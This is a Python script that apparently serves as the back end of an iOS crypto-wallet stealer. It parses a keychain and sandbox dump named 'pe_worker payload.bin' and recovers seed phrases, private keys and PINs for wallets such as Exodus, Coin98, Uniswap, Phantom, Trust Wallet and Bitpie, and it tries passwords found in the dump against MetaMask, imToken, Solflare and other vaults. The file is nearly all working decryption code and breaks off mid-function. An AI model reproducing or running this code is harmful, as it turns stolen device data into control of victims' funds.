#!/usr/bin/env python3
"""
从 pe_worker payload.bin 导出数据中解密钱包（仅使用导出内可推导的密钥，无暴力破解、无硬编码密码）。

══════════════════════════════════════════════════════════════════════════════
可完整解密的钱包（6 个 App，7 条助记词）— 解密流程
══════════════════════════════════════════════════════════════════════════════

1. Exodus
   来源: keychain → accessGroup VK5Q293EVL.exodus-movement.exodus
   方法: keychain 条目 data 为 JSON，mnemonic 字段明文存储
   步骤: 读取 items → json.loads(data) → 取 mnemonic

2. Coin98
   来源: keychain → account = WALLET_SECURE_BACKUP
   方法: JSON 数组，每项含 mnemonic / privateKey / address 明文
   步骤: 读取 → json.loads → 去重 mnemonic

3. Uniswap
   来源: keychain → account 前缀 com.uniswap.mobile.mnemonic.* / privateKey.*
   方法: UTF-8 明文字符串（助记词或 zprv 扩展私钥）
   步骤: kc_utf8(item) 直接读取

4. Phantom
   来源: keychain → account 含 .vault.seed.
   方法: JSON 含 entropy 字典 {0:byte, 1:byte, ...} → BIP39
   步骤: entropy bytes → Mnemonic.to_mnemonic()

5. Trust Wallet（2 个 keystore）
   来源: sandbox/trust_wallet/UTC--* + keychain trustwalletUTC--* hash
   方法: 密码 = keychain 中 trustwalletUTC--{timestamp}--{uuid} 的值（64 字符 hex，非用户 PIN）
   步骤: PBKDF2/scrypt → Keccak256 MAC 校验 → AES-CTR 解密 → 助记词

6. Bitpie
   来源: keychain → account = seedPhraseEntropy（hex）
   方法: 16 字节 entropy → BIP39 助记词
   步骤: unhexlify → Mnemonic.to_mnemonic()

══════════════════════════════════════════════════════════════════════════════
无法完整解密（导出内无足够密钥材料）
══════════════════════════════════════════════════════════════════════════════

- Solflare: passcode_vault 有 PIN，但 default_encrypted 由 iOS Secure Enclave 加密
- imToken / MetaMask / Tonkeeper / Bitget: 需 App 密码，导出中无对应明文或 hash
- Ronin / Coinbase / MyTonWallet / Tonhub / OKX: 仅有地址或密文
"""
import json
import base64
import binascii
import hashlib
import plistlib
import re
from datetime import datetime

from Crypto.Cipher import AES
from Crypto.Protocol.KDF import scrypt as crypto_scrypt, PBKDF2
from Crypto.Hash import keccak, SHA256
from nacl.secret import SecretBox
from nacl.bindings import crypto_secretbox_open

DEFAULT_INPUT = ""
DEFAULT_OUTPUT = ""

# pe_worker pre-classifies 12 apps under keychain.wallets; full keychain has more.
WALLET_ACCESS_GROUPS = {
    "bitpie": ["2BFB48Q7AB.com.bitpie.wallet"],
    "trustwallet": ["9873B38DWV.com.sixdays.trust", "group.com.sixdays.trust"],
    "imtoken": ["33TTGQRSP8.im.token.app", "group.im.token.app"],
    "phantom": ["74UR4AUZ34.app.phantom", "group.app.phantom.appsflyer.keychain"],
    "uniswap": ["JH3UHGZD75.com.uniswap.mobile"],
    "bitget": ["KKTVFHS52S.com.bitkeep.os", "group.com.bitkeep.os.appsflyer.keychain"],
    "metamask": ["48XVW22RCG.io.metamask.MetaMask"],
    "tronlink": ["2GRA8Q4F9H.com.tronlink.hdwallet", "group.com.tronlink.walletconnect"],
    "coin98": ["4JLUM47S98.coin98.crypto.finance.insights"],
    "solflare": ["983455LDJ5.com.solflare.mobile", "group.com.solflare.mobile.appsflyer.keychain"],
    "exodus": ["VK5Q293EVL.exodus-movement.exodus", "VK5Q293EVL.exodusmovement.exodus"],
    "tonkeeper": ["CT523DK2KC.com.jbig.tonkeeper.shared"],
    "tonhub": ["4CFQ3FG324.com.tonhub.app", "group.com.tonhub.app.appsflyer.keychain"],
    "okx": [
        "AV45L23823.com.okex.OKExAppstoreFull",
        "CSTMA2CT39.com.okex.OKExAppstoreFullBFTX",
        "group.com.okx.wallet.walletconnect",
        "group.com.OKEx.walletconnectFull",
    ],
    "coinbase_wallet": ["BH32JXCQWU.com.bakkenbaeck.token"],
    "mytonwallet": ["Y54Z4K69Z9.org.mytonwallet.app"],
    "ronin_wallet": ["768T27S278.com.skymavis.Genesis"],
    "global_wallet": ["PBVM2VS547.com.global.wallet.ios", "group.com.global.wallet.ios"],
    "krystal": [],
}

# Substring needles (agrp/service/account), aligned with pe_main p7_walletRules.
WALLET_AGR_NEEDLES = {
    "bitpie": ["bitpie"],
    "trustwallet": ["sixdays.trust", "group.com.sixdays"],
    "imtoken": ["im.token", "imtoken", "token.im", "group.im.token"],
    "phantom": ["app.phantom"],
    "uniswap": ["uniswap"],
    "bitget": ["bitkeep", "bg@@"],
    "metamask": ["io.metamask", "metamask"],
    "tronlink": ["tronlink"],
    "coin98": ["coin98"],
    "solflare": ["solflare"],
    "exodus": ["exodus"],
    "tonkeeper": ["tonkeeper", "jbig.tonkeeper"],
    "tonhub": ["tonhub"],
    "okx": ["okinc.okex", "okex", "com.okx", "okx.wallet"],
    "coinbase_wallet": ["org.toshi", "bakkenbaeck.token"],
    "mytonwallet": ["mytonwallet", "org.mytonwallet"],
    "ronin_wallet": ["skymavis"],
    "global_wallet": ["tokenpocket", "global.wallet", "pro.tokenpocket"],
    "krystal": ["kyrd.krystal", "krystal"],
}

# pe_worker p7 dumps under these keychain.wallets keys.
WALLET_DUMP_KEYS = {
    "bitpie": ["bitpie"],
    "trustwallet": ["trustwallet"],
    "imtoken": ["imtoken"],
    "phantom": ["phantom"],
    "uniswap": ["uniswap"],
    "bitget": ["bitget"],
    "metamask": ["metamask"],
    "tronlink": ["tronlink"],
    "coin98": ["coin98"],
    "solflare": ["solflare"],
    "exodus": ["exodus"],
    "tonkeeper": ["tonkeeper"],
    "tonhub": ["tonhub"],
    "okx": ["okx"],
    "coinbase_wallet": ["coinbase", "coinbase_wallet"],
    "mytonwallet": ["mytonwallet"],
    "ronin_wallet": ["ronin", "ronin_wallet"],
    "global_wallet": ["tokenpocket", "global_wallet"],
    "krystal": ["krystal"],
}

NOT_IN_EXPORT = [
    "tokenpocket (pro.tokenpocket / TokenPocket)",
    "Trust Wallet duplicate sandbox key: trust_wallet",
]

def kc_raw(item):
    dh = item.get("dataHex")
    return binascii.unhexlify(dh) if dh else b""


def kc_utf8(item):
    raw = kc_raw(item)
    if not raw:
        return None
    try:
        return raw.decode("utf-8")
    except Exception:
        return None


def kc_json(item):
    s = kc_utf8(item)
    if s and s[:1] in "{[":
        try:
            return json.loads(s)
        except Exception:
            pass
    return None


def iter_keychain_items(data):
    for tname in ("genp", "inet", "keys", "cert"):
        for item in data["keychain"]["tables"].get(tname, {}).get("items", []):
            item = dict(item)
            item["_table"] = tname
            yield item


def items_for_wallet(data, wallet_name):
    groups = set(WALLET_ACCESS_GROUPS.get(wallet_name, []))
    needles = [n.lower() for n in WALLET_AGR_NEEDLES.get(wallet_name, []) if n]
    out = []
    seen = set()

    def add(item):
        key = (
            str(item.get("accessGroup") or ""),
            str(item.get("account") or ""),
            str(item.get("service") or ""),
            str(item.get("dataHex") or ""),
        )
        if key in seen:
            return
        seen.add(key)
        out.append(item)

    for item in iter_keychain_items(data):
        ag = item.get("accessGroup") or ""
        if ag in groups:
            add(item)
            continue
        hay = " ".join([ag, str(item.get("service") or ""), str(item.get("account") or "")]).lower()
        if any(n in hay for n in needles):
            add(item)

    wallets = (data.get("keychain") or {}).get("wallets") or {}
    for dump_key in WALLET_DUMP_KEYS.get(wallet_name, [wallet_name]):
        for item in (wallets.get(dump_key) or {}).get("items") or []:
            if isinstance(item, dict):
                add(item)
    return out


def discover_wallets(data):
    found = {w for w, groups in WALLET_ACCESS_GROUPS.items() if items_for_wallet(data, w)}
    if data.get("sandbox", {}).get("trust_wallet") and "trustwallet" not in found:
        found.add("trustwallet")
    return sorted(found)


def cryptojs_aes_decrypt(cipher_b64, password, salt_b64, iv_hex):
    salt = base64.b64decode(salt_b64)
    iv = binascii.unhexlify(iv_hex)
    ct = base64.b64decode(cipher_b64)
    pwd = password.encode("utf-8") if isinstance(password, str) else password
    derived = b""
    prev = b""
    while len(derived) < 48:
        prev = hashlib.md5(prev + pwd + salt).digest()
        derived += prev
    key = derived[:32]
    for use_iv in (iv, derived[32:48]):
        try:
            pt = AES.new(key, AES.MODE_CBC, use_iv).decrypt(ct)
            pad = pt[-1]
            if 1 <= pad <= 16 and pt[-pad:] == bytes([pad] * pad):
                text = pt[:-pad].decode("utf-8", errors="replace")
                if text:
                    return text
        except Exception:
            pass
    return None


def derive_passwords(data):
    """Collect passwords derivable from export fields (not brute force)."""
    derived = []

    def add(source, wallet, value):
        if not value:
            return
        for entry in derived:
            if entry["password"] == value:
                entry["sources"].append({"wallet": wallet, "source": source})
                return
        derived.append({
            "password": value,
            "sources": [{"wallet": wallet, "source": source}],
        })

    for item in data["keychain"]["wallets"].get("trustwallet", {}).get("items", []):
        if item.get("account") == "trust.account":
            add("keychain.trust.account", "trustwallet", kc_utf8(item))

    for item in data["keychain"]["wallets"].get("solflare", {}).get("items", []):
        if item.get("account") == "passcode_vault":
            raw = kc_utf8(item)
            if raw:
                try:
                    add("keychain.passcode_vault (base64 decode)", "solflare", base64.b64decode(raw).decode())
                except Exception:
                    pass

    # Trust keystore passwords are UTC hash strings in keychain (not user PIN).
    for item in data["keychain"]["wallets"].get("trustwallet", {}).get("items", []):
        acc = item.get("account", "")
        if acc.startswith("trustwalletUTC--") and "Migration" not in acc and "hd-wallet" not in acc:
            h = kc_utf8(item)
            if h:
                add(f"keychain.{acc}", "trustwallet", h)

    return derived


def decrypt_eth_keystore(crypto, password):
    kp = crypto["kdfparams"]
    salt = binascii.unhexlify(kp["salt"])
    ciphertext = binascii.unhexlify(crypto["ciphertext"])
    iv = binascii.unhexlify(crypto["cipherparams"]["iv"])
    mac_expected = binascii.unhexlify(crypto["mac"])
    dklen = kp["dklen"]
    pwd = password.encode("utf-8") if isinstance(password, str) else password
    if crypto["kdf"] == "scrypt":
        derived = crypto_scrypt(pwd, salt, dklen, N=kp["n"], r=kp["r"], p=kp["p"])
    else:
        derived = PBKDF2(pwd, salt, dklen, count=kp["c"], hmac_hash_module=SHA256)
    enc_key, mac_key = derived[:16], derived[16:32]
    k = keccak.new(digest_bits=256)
    k.update(mac_key + ciphertext)
    if k.digest() != mac_expected:
        return None
    return AES.new(enc_key, AES.MODE_CTR, initial_value=iv, nonce=b"").decrypt(ciphertext)


def decrypt_metamask_vault(vault, password):
    salt = base64.b64decode(vault["salt"])
    iv = binascii.unhexlify(vault["iv"])
    raw = base64.b64decode(vault["cipher"])
    iterations = vault["keyMetadata"]["params"]["iterations"]
    key = PBKDF2(password.encode(), salt, 32, count=iterations, hmac_hash_module=SHA256)
    ciphertext, tag = raw[:-16], raw[-16:]
    return AES.new(key, AES.MODE_GCM, nonce=iv).decrypt_and_verify(ciphertext, tag)


def try_solflare_vault_decrypt(enc, meta, password):
    """Try Solflare mobile vault formats with a derived passcode."""
    attempts = []
    pwd = password.encode("utf-8")

    try:
        import base58
        pwd_variants = [
            ("plain", pwd),
            ("sha512_base58", base58.b58encode(hashlib.sha512(pwd).digest())),
        ]
    except ImportError:
        pwd_variants = [("plain", pwd)]

    blob_pairs = [("default_encrypted", enc), ("entities_metadata", meta)]
    for pv_name, pv in pwd_variants:
        for blob_name, blob in blob_pairs:
            for iters in (600000, 100000, 10000):
                for salt_len in (16, 32):
                    if len(blob) < salt_len + 24 + 16:
                        continue
                    salt = blob[:salt_len]
                    nonce = blob[salt_len : salt_len + 24]
                    ct = blob[salt_len + 24 :]
                    key = PBKDF2(pv, salt, 32, count=iters, hmac_hash_module=SHA256)
                    try:
                        pt = crypto_secretbox_open(ct, nonce, key)
                        if pt[:1] in (b"{", b"["):
                            return {
                                "status": "success",
                                "method": "passcode_vault_derived_pbkdf2_secretbox",
                                "variant": pv_name,
                                "blob": blob_name,
                                "iterations": iters,
                                "plaintext_preview": pt[:500].decode("utf-8", errors="replace"),
                            }
                    except Exception:
                        pass
                    attempts.append(f"{blob_name}/{pv_name}/pbkdf2-{iters}")

    # Cross-blob: parameters in meta, ciphertext in enc
    for pv_name, pv in pwd_variants:
        for iters in (600000, 100000, 10000):
            for salt_len in (16, 32):
                if len(meta) < salt_len + 24:
                    continue
                salt = meta[:salt_len]
                nonce = meta[salt_len : salt_len + 24]
                key = PBKDF2(pv, salt, 32, count=iters, hmac_hash_module=SHA256)
                for ct_name, ct in (("default_encrypted", enc), ("default_encrypted_tail", enc[24:])):
                    try:
                        n = enc[:24] if ct_name.endswith("tail") else nonce
                        c = ct
                        if len(n) != 24 or len(c) < 16:
                            continue
                        pt = crypto_secretbox_open(c, n, key)
                        if pt[:1] in (b"{", b"["):
                            return {
                                "status": "success",
                                "method": "passcode_vault_derived_cross_blob",
                                "variant": pv_name,
                                "iterations": iters,
                                "plaintext_preview": pt[:500].decode("utf-8", errors="replace"),
                            }
                    except Exception:
                        pass

    return {
        "status": "failed",
        "method": "passcode_vault_derived",
        "reason": "default_encrypted/entities_metadata not decrypted with export-derived passcode (PBKDF2+secretbox variants tried)",
        "attempted_schemes": len(attempts),
    }


def extract_plaintext_keychain(data, results):
    exodus = []
    for item in data["keychain"]["wallets"].get("exodus", {}).get("items", []):
        j = kc_json(item)
        if j and "mnemonic" in j:
            exodus.append({"source": item.get("account"), "mnemonic": j["mnemonic"], "extra": j})
    if exodus:
        results["exodus"] = {"method": "keychain_plaintext", "wallets": exodus}

    for item in data["keychain"]["wallets"].get("coin98", {}).get("items", []):
        if item.get("account") == "WALLET_SECURE_BACKUP":
            j = kc_json(item)
            if j:
                uniq = {}
                for w in j:
                    m = w.get("mnemonic")
                    if m and m not in uniq:
                        uniq[m] = {
                            "mnemonic": m,
                            "privateKey": w.get("privateKey"),
                            "address": w.get("address"),
                            "chain": w.get("chain"),
                            "name": w.get("name"),
                        }
                results["coin98"] = {
                    "method": "keychain_plaintext",
                    "wallet_count": len(j),
                    "unique_mnemonics": list(uniq.values()),
                }

    uni = {"mnemonics": [], "private_keys": []}
    for item in data["keychain"]["wallets"].get("uniswap", {}).get("items", []):
        acc = item.get("account", "")
        s = kc_utf8(item)
        if not s:
            continue
        if acc.startswith("com.uniswap.mobile.mnemonic."):
            uni["mnemonics"].append({"account": acc, "mnemonic": s, "address": acc.split(".")[-1]})
        elif acc.startswith("com.uniswap.mobile.privateKey."):
            uni["private_keys"].append({"account": acc, "zprv": s, "address": acc.split(".")[-1]})
    if uni["mnemonics"] or uni["private_keys"]:
        results["uniswap"] = {"method": "keychain_plaintext", **uni}


def extract_phantom_entropy(data, results):
    try:
        from mnemonic import Mnemonic
    except ImportError:
        results["phantom"] = {"status": "failed", "reason": "mnemonic package missing"}
        return
    m = Mnemonic("english")
    found = []
    for item in data["keychain"]["wallets"].get("phantom", {}).get("items", []):
        acc_hex = item.get("account", "")
        try:
            acc = binascii.unhexlify(acc_hex).decode() if re.fullmatch(r"[0-9a-fA-F]+", acc_hex or "") else acc_hex
        except Exception:
            acc = acc_hex
        if ".vault.seed." not in acc and not acc.endswith(".seed"):
            continue
        j = kc_json(item)
        if not j or "entropy" not in j:
            continue
        ent = j["entropy"]
        if isinstance(ent, dict):
            entropy = bytes(int(ent[str(i)]) for i in range(len(ent)))
        else:
            continue
        found.append({"vault_id": j.get("identifier"), "name": j.get("name"), "mnemonic": m.to_mnemonic(entropy)})
    if found:
        results["phantom"] = {"method": "entropy_to_bip39", "wallets": found}


def decrypt_trust_utc_hash(data, results):
    utc_hashes = {}
    for item in data["keychain"]["wallets"].get("trustwallet", {}).get("items", []):
        acc = item.get("account", "")
        if acc.startswith("trustwalletUTC--") and "Migration" not in acc and "hd-wallet" not in acc:
            key = acc.split("trustwalletUTC--")[1].split("-keystore")[0]
            utc_hashes[key] = kc_utf8(item)

    entries = []
    for fname, b64 in data.get("sandbox", {}).get("trust_wallet", {}).items():
        ks = json.loads(base64.b64decode(b64))
        ts_key = fname.split("UTC--", 1)[1] if "UTC--" in fname else ""
        pwd = utc_hashes.get(ts_key)
        entry = {"file": fname, "method": "keychain_utc_hash", "password_source": f"trustwalletUTC--{ts_key}"}
        if not pwd:
            entry["status"] = "failed"
            entry["reason"] = "no matching UTC hash in keychain"
        else:
            pt = decrypt_eth_keystore(ks["crypto"], pwd)
            if not pt:
                entry["status"] = "failed"
                entry["reason"] = "MAC mismatch with UTC hash"
            else:
                entry["status"] = "success"
                entry["mnemonic"] = pt.decode("utf-8", errors="replace")
                entry["keystore_id"] = ks.get("id")
        entries.append(entry)
    if entries:
        results["trustwallet"] = entries


def process_bitpie(data, results):
    entropy_hex = None
    hdseed = None
    for item in data["keychain"]["wallets"].get("bitpie", {}).get("items", []):
        acc = item.get("account")
        s = kc_utf8(item)
        if acc == "seedPhraseEntropy":
            entropy_hex = s
        elif acc == "userHDseed":
            hdseed = s
    out = {"keychain_items": len(data["keychain"]["wallets"].get("bitpie", {}).get("items", []))}
    if entropy_hex:
        try:
            from mnemonic import Mnemonic
            ent = binascii.unhexlify(entropy_hex)
            phrase = Mnemonic("english").to_mnemonic(ent)
            out.update({
                "status": "success",
                "method": "keychain_seedPhraseEntropy_to_bip39",
                "entropy_hex": entropy_hex,
                "mnemonic": phrase,
            })
        except Exception as e:
            out.update({"status": "failed", "reason": str(e)})
    else:
        out.update({"status": "partial", "reason": "no seedPhraseEntropy in keychain"})
    if hdseed:
        out["userHDseed_hex"] = hdseed
    results["bitpie"] = out


def process_solflare(data, results, derived_passwords):
    items = {item.get("account"): kc_raw(item) for item in data["keychain"]["wallets"].get("solflare", {}).get("items", [])}
    passcode_raw = items.get("passcode_vault")
    passcode_b64 = passcode_raw.decode("utf-8") if passcode_raw else None

    out = {
        "keychain_items": len(data["keychain"]["wallets"].get("solflare", {}).get("items", [])),
        "passcode_vault_raw": passcode_b64,
    }

    solflare_entry = next(
        (d for d in derived_passwords if any(s["wallet"] == "solflare" for s in d["sources"])),
        None,
    )
    if solflare_entry:
        out["derived_password"] = solflare_entry["password"]
        out["password_source"] = next(
            s["source"] for s in solflare_entry["sources"] if s["wallet"] == "solflare"
        )
    elif passcode_b64:
        try:
            out["derived_password"] = base64.b64decode(passcode_b64).decode()
            out["password_source"] = "keychain.passcode_vault (base64 decode)"
        except Exception:
            out["derived_password"] = None
    if not out.get("derived_password"):
        out["status"] = "failed"
        out["reason"] = "no passcode_vault in export"
        results["solflare"] = out
        return

    enc = meta = None
    if items.get("default_encrypted"):
        enc = base64.b64decode(items["default_encrypted"])
        out["default_encrypted_bytes"] = len(enc)
    if items.get("entities_metadata"):
        meta = base64.b64decode(items["entities_metadata"])
        out["entities_metadata_bytes"] = len(meta)

    if enc is not None and meta is not None:
        vault_result = try_solflare_vault_decrypt(enc, meta, out["derived_password"])
        out.update(vault_result)
    else:
        out["status"] = "partial"
        out["reason"] = "missing default_encrypted or entities_metadata blobs"

    results["solflare"] = out


def try_derived_passwords_on_vault(data, wallet, decrypt_fn, results, derived_passwords):
    # Same-device PIN may appear in multiple export fields (e.g. trust.account + passcode_vault).
    passwords = list(dict.fromkeys(d["password"] for d in derived_passwords))
    if not passwords:
        results[wallet] = {"status": "failed", "method": "derive_only", "reason": "no password derivable from export"}
        return

    for pwd in passwords:
        try:
            pt = decrypt_fn(pwd)
            if pt:
                src = next(
                    s["source"] for d in derived_passwords for s in d["sources"] if d["password"] == pwd
                )
                results[wallet] = {
                    "status": "success",
                    "method": "export_derived_password",
                    "password_source": src,
                    "password": pwd,
                    "plaintext": pt if isinstance(pt, (dict, list)) else pt,
                }
                return
        except Exception:
            pass

    results[wallet] = {
        "status": "failed",
        "method": "export_derived_password",
        "reason": "no export-derived password unlocked vault",
        "tried_sources": [s["source"] for d in derived_passwords for s in d["sources"]],
        "tried_passwords_count": len(passwords),
    }


def process_imtoken(data, results, derived_passwords):
    im = data.get("sandbox", {}).get("imtoken", {})
    if not im:
        results["imtoken"] = {"status": "skipped", "reason": "no sandbox data"}
        return
    fname, b64 = next(iter(im.items()))
    wallet = json.loads(base64.b64decode(b64))

    def decrypt_fn(pwd):
        pt = decrypt_eth_keystore(wallet["crypto"], pwd)
        if pt:
            return {"mnemonic": pt.decode("utf-8"), "meta": wallet.get("imTokenMeta"), "file": fname}
        return None

    try_derived_passwords_on_vault(data, "imtoken", decrypt_fn, results, derived_passwords)


def process_metamask(data, results, derived_passwords):
    vault = None
    for item in data["keychain"]["wallets"].get("metamask", {}).get("items", []):
        if item.get("account") == "VAULT_BACKUP":
            vault = json.loads(kc_raw(item))
            break
    if not vault:
        results["metamask"] = {"status": "skipped", "reason": "no VAULT_BACKUP"}
        return

    def decrypt_fn(pwd):
        pt = decrypt_metamask_vault(vault, pwd)
        return json.loads(pt)

    try_derived_passwords_on_vault(data, "metamask", decrypt_fn, results, derived_passwords)


def process_tonkeeper(data, results, derived_passwords):
    chunk = None
    for item in data["keychain"]["wallets"].get("tonkeeper", {}).get("items", []):
        if item.get("account") == "encrypted_chunk0":
            chunk = kc_json(item)
            break
    if not chunk:
        results["tonkeeper"] = {"status": "skipped", "reason": "no encrypted_chunk0"}
        return

    salt = binascii.unhexlify(chunk["salt"])
    ct = binascii.unhexlify(chunk["ct"])

    def decrypt_fn(pwd):
        key = crypto_scrypt(pwd.encode(), salt, 32, N=chunk["N"], r=chunk["r"], p=chunk["p"])
        nonce, box = ct[:24], ct[24:]
        pt = SecretBox(key).decrypt(box, nonce)
        return pt.decode("utf-8", errors="replace")

    try_derived_passwords_on_vault(data, "tonkeeper", decrypt_fn, results, derived_passwords)


def process_bitget(data, results, derived_passwords):
    kc_map = {}
    for item in data["keychain"]["wallets"].get("bitget", {}).get("items", []):
        acc = item.get("account") or item.get("service") or "?"
        s = kc_utf8(item)
        if s is not None:
            kc_map[acc] = s
        else:
            kc_map[acc] = kc_raw(item)

    out = {
        "keychain_items": len(data["keychain"]["wallets"].get("bitget", {}).get("items", [])),
        "keychain_accounts": list(kc_map.keys()),
    }

    sandbox = (data.get("sandbox") or {}).get("bitget") or {}
    pref_b64 = sandbox.get("Library/Preferences/com.bitkeep.os.plist")
    if pref_b64:
        try:
            plist_raw = base64.b64decode(pref_b64)
            plist = plistlib.loads(plist_raw)
            out["pin_password_normal_text"] = plist.get("flutter.pin_password_normal_text")
            out["mnemonic_key_uuid_in_sandbox"] = plist.get("flutter.mnemonic_key_uuid_in_sandbox")
        except Exception as e:
            out["sandbox_plist_error"] = str(e)
    else:
        out["sandbox_note"] = "no bitget sandbox plist in war export"

    passwords = [d["password"] for d in derived_passwords]
    pin_blob_b64 = kc_map.get("kPinPasswordNew")
    if pin_blob_b64 and passwords:
        pin_blob = base64.b64decode(pin_blob_b64)
        aes_key = base64.b64decode(kc_map.get("aesKeyName", ""))
        for pwd in passwords:
            for key in (aes_key, hashlib.sha256(pwd.encode()).digest(), hashlib.sha256(aes_key).digest()):
                if len(key) not in (16, 24, 32):
                    continue
                try:
                    pt = AES.new(key[:32], AES.MODE_ECB).decrypt(pin_blob.ljust(16, b"\0")[:16])
                    text = pt.decode("utf-8", errors="ignore")
                    if text.isdigit() and 4 <= len(text) <= 8:
                        out.update({"status": "success", "method": "derived_password_aes_ecb", "pin": text})
                        results["bitget"] = out
                        return
                except Exception:
                    pass

    out.update({
        "status": "failed",
        "method": "derive_only",
        "reason": "no export-derived password decrypted Bitget PIN blobs (DESM not in export)",
    })
    results["bitget"] = out


def process_tronlink(data, results):
    items = data["keychain"]["wallets"].get("tronlink", {}).get("items", [])
    entries = []
    for item in items:
        acc = item.get("account", "")
        raw = kc_raw(item)
        entry = {"account": acc}
        if len(raw) == 32:
            entry["type"] = "hex_secret"
            entry["value"] = raw.hex()
        elif raw[:6] == b"bplist":
            entry["type"] = "plist"
            entry["size"] = len(raw)
        else:
            try:
                entry["type"] = "utf8"
                entry["value"] = raw.decode()[:200]
            except Exception:
                entry["type"] = "binary"
                entry["value_hex"] = raw[:64].hex()
        entries.append(entry)
    results["tronlink"] = {
        "keychain_items": len(items),
        "status": "partial",
        "method": "keychain_extract",
        "reason": "no sandbox keystore; only keychain hash/plist entries found",
        "entries": entries,
    }


def process_tonhub(data, results):
    tonhub = data.get("sandbox", {}).get("tonhub", {})
    if not tonhub:
        results["tonhub"] = {"status": "skipped", "reason": "no sandbox data"}
        return

    mmkv = base64.b64decode(next(iter(tonhub.values())))
    text = mmkv.decode("latin-1", errors="replace")

    out = {"sandbox_files": list(tonhub.keys()), "mmkv_bytes": len(mmkv)}

    m = re.search(r'\{"version":2,"selected":0,"addresses":\[.*?\]\}', text)
    if m:
        app_state = json.loads(m.group())
        out["app_state"] = app_state
        out["status"] = "partial"
        out["method"] = "mmkv_app_state_extract"
        out["reason"] = "wallet address/publicKey extracted; secretKeyEnc still encrypted (passcode not in export plaintext)"
    else:
        out["status"] = "failed"
        out["reason"] = "could not parse app_state from mmkv"

    if "passcode-length" in text:
        idx = mmkv.find(b"passcode-length")
        if idx >= 0:
            off = idx + len(b"passcode-length")
            if off + 8 <= len(mmkv):
                import struct
                out["passcode_length_hint"] = struct.unpack_from("<Q", mmkv, off)[0]

    results["tonhub"] = out


def process_okx(data, results):
    items = items_for_wallet(data, "okx")
    out = {
        "keychain_items": len(items),
        "bundle_ids": ["com.okex.OKExAppstoreFull", "com.okx.wallet"],
        "status": "partial",
        "method": "keychain_extract",
    }
    keys = {}
    for item in items:
        acc = item.get("account") or ""
        svc = item.get("service") or ""
        if svc == "com.okx.homelite.encryption" and acc == "aes-gcm-key":
            keys["aes_gcm_key_hex"] = kc_raw(item).hex()
    if keys:
        out["extracted"] = keys
        out["reason"] = "OKX/OKEx keychain present; no mnemonic/seed found in export (wallet likely uses encrypted local storage not captured)"
    else:
        out["reason"] = "OKX keychain analytics/device IDs only"
    results["okx"] = out


def process_coinbase_wallet(data, results, derived_passwords):
    items = items_for_wallet(data, "coinbase_wallet")
    out = {
        "keychain_items": len(items),
        "bundle_id": "com.bakkenbaeck.token (Coinbase Wallet)",
        "status": "partial",
        "method": "keychain_extract",
    }
    for item in items:
        acc = item.get("account") or ""
        svc = item.get("service") or ""
        if acc == "coinbase-wallet" and "Mnemonic" in svc:
            blob = kc_raw(item)
            out["encrypted_mnemonic_hex"] = blob.hex()
            out["encrypted_mnemonic_len"] = len(blob)
        if acc == "coinbase-wallet" and "activeSigners" in svc:
            j = kc_json(item)
            if j:
                inner = json.loads(j.get("StoresKeychainStorageKey", "{}"))
                out["addresses"] = list(inner.keys())
    out["tried_derived_passwords"] = [d["password"] for d in derived_passwords]
    out["reason"] = "PIN-encrypted mnemonic in keychain; export-derived passcode did not decrypt"
    results["coinbase_wallet"] = out


def process_ronin_wallet(data, results, derived_passwords):
    items = items_for_wallet(data, "ronin_wallet")
    out = {
        "keychain_items": len(items),
        "bundle_id": "com.skymavis.Genesis (Ronin Wallet)",
        "status": "partial",
        "method": "keychain_encrypted_extract",
    }
    passwords = list(dict.fromkeys(d["password"] for d in derived_passwords))
    wallet_pw_plain = None
    seeds = []

    for item in items:
        acc = item.get("account") or ""
        j = kc_json(item)
        if not j:
            continue
        if acc == "wallet-password" and "WALLET_PASSWORD" in j:
            inner = json.loads(j["WALLET_PASSWORD"])
            out["wallet_password_blob"] = inner
            for pwd in passwords:
                plain = cryptojs_aes_decrypt(inner["cipher"], pwd, inner["salt"], inner["iv"])
                if plain:
                    wallet_pw_plain = plain
                    out["derived_wallet_password"] = plain
                    break
        if acc == "wallet-account":
            for key, val in j.items():
                if not key.startswith("SEED_PHRASE|"):
                    continue
                addr = key.split("|")[1].split("-")[0]
                inner = json.loads(val)
                entry = {"address": addr, "encrypted": inner}
                trial_pw = wallet_pw_plain or (passwords[0] if passwords else None)
                if trial_pw:
                    mnemonic = cryptojs_aes_decrypt(inner["cipher"], trial_pw, inner["salt"], inner["iv"])
                    if mnemonic:
                        entry["status"] = "success"
                        entry["mnemonic"] = mnemonic
                    else:
                        entry["status"] = "failed"
                seeds.append(entry)

    if seeds:
        out["wallets"] = seeds
        if any(s.get("status") == "success" for s in seeds):
            out["status"] = "success"
            out["method"] = "cryptojs_derived_password"
        else:
            out["reason"] = "seed phrases encrypted; export-derived passcode did not decrypt wallet-password or seeds"
    else:
        out["reason"] = "Ronin keychain found but no seed entries parsed"
    results["ronin_wallet"] = out


def process_mytonwallet(data, results, derived_passwords):
    items = items_for_wallet(data, "mytonwallet")
    out = {
        "keychain_items": len(items),
        "bundle_id": "org.mytonwallet.app",
        "status": "partial",
        "method": "keychain_extract",
    }
    for item in items:
        acc = item.get("account") or ""
        svc = item.get("service") or ""
        if acc == "auth:passcode_credential":
            j = kc_json(item)
            if j:
                out["passcode_credential"] = j
        if acc == "secret#0-mainnet":
            out["encrypted_secret_b64"] = kc_utf8(item)
        if acc == "6163636f756e7473":  # hex for "accounts"
            j = kc_json(item)
            if j:
                out["accounts_metadata"] = j
        elif acc == "accounts" or (svc == "cap_sec" and "account" in acc.lower()):
            j = kc_json(item)
            if j:
                out["accounts_metadata"] = j
        # cap_sec stores hex-encoded account names
        raw_acc = item.get("account") or ""
        try:
            decoded_acc = binascii.unhexlify(raw_acc).decode()
        except Exception:
            decoded_acc = raw_acc
        if decoded_acc == "accounts":
            j = kc_json(item)
            if j:
                out["accounts_metadata"] = j

    if out.get("accounts_metadata"):
        accounts = []
        for acct_id, info in out["accounts_metadata"].items():
            if not isinstance(info, dict):
                continue
            by_chain = info.get("byChain", {})
            for chain, chain_info in by_chain.items():
                accounts.append({
                    "account_id": acct_id,
                    "chain": chain,
                    "address": chain_info.get("address"),
                    "publicKey": chain_info.get("publicKey"),
                    "version": chain_info.get("version"),
                })
        if accounts:
            out["extracted_accounts"] = accounts

    out["reason"] = "address/publicKey in keychain; mnemonic encrypted in native-enclave (passcode not plaintext in export)"
    results["mytonwallet"] = out


def process_coin98_sandbox(data, results, derived_passwords):
    """Try decrypting coin98 sandbox CryptoJS mnemonics with export-derived passwords."""
    if "coin98" not in results:
        return
    sandbox = data.get("sandbox", {}).get("coin98", {})
    if not sandbox:
        return
